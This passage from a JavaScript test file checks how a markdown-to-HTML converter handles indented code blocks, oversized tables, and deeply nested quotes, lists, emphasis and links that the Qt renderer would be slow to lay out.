    "<p>Run:</p><pre>    x = *a*\n\n      def __init__(self): # &lt;b&gt;</pre><p>Then <i>done</i>.</p>");
  assert.equal(rich("\tgit status\n\tgit diff"), "<pre>    git status\n    git diff</pre>");
  assert.equal(rich("- a\n\n      *x*\n      y"), "<ul><li><p>a</p><pre>    *x*\n    y</pre></li></ul>");
  // Inside a paragraph it is a wrapped line.
  assert.equal(rich("one\n    *two*"), "<p>one\n<i>two</i></p>");
});

test("a table too large for Qt to lay out is shown as typed", () => {
  const table = "a|b\n-|-\n" + "x|y\n".repeat(1200);
  assert.ok(!rich(table).includes("<table"));
  assert.ok(rich(table).startsWith("<pre>a|b\n-|-\nx|y\n"));
  assert.ok(rich("a|b\n-|-\n" + "x|y\n".repeat(900)).includes("<table"));
});

test("nesting stops at a depth Qt can still draw", () => {
  // Each quote level costs Qt 80 px of width: 40 levels left one letter per line.
  assert.equal((rich(">".repeat(40) + " x").match(/<blockquote>/g) || []).length, 4);
  let list = "";
  for (let k = 0; k < 40; k++) list += "  ".repeat(k) + "- x\n";
  assert.equal((rich(list).match(/<ul>/g) || []).length, 8);
  // And 8 tags inside one another (15 s for 160 kB): the pairs around them stay as typed.
  assert.equal(rich("*a ".repeat(20) + "c* ".repeat(20)), `<p>${"*a ".repeat(12)}${"<i>a ".repeat(8)}${"c</i> ".repeat(8)}${"c* ".repeat(12)}</p>`);
  const mixed = rich("**a <kbd>b *[".repeat(10) + "x" + "](http://a)* </kbd> **".repeat(10));
  onlyOwnMarkup(mixed, "nested tags of every kind");
  let deep = 0, deepest = 0;
  for (const [, end] of mixed.matchAll(/<(\/?)(?:b|i|code)>/g)) deepest = Math.max(deepest, deep += end ? -1 : 1);
  assert.equal(deepest, 8);
  // Stars that open and are never closed count for nothing.
  assert.ok(rich("*.a *.b *.c *.d *.e *.f *.g *.h *.i and **bold**").endsWith("<b>bold</b></p>"));
  // Qt lays out anchors inside anchors in quadratic time (31 s for 600 kB): there is never one.
  assert.equal((rich("[".repeat(500) + "x" + "](http://a)".repeat(500)).match(/<a /g) || []).length, 1);
});
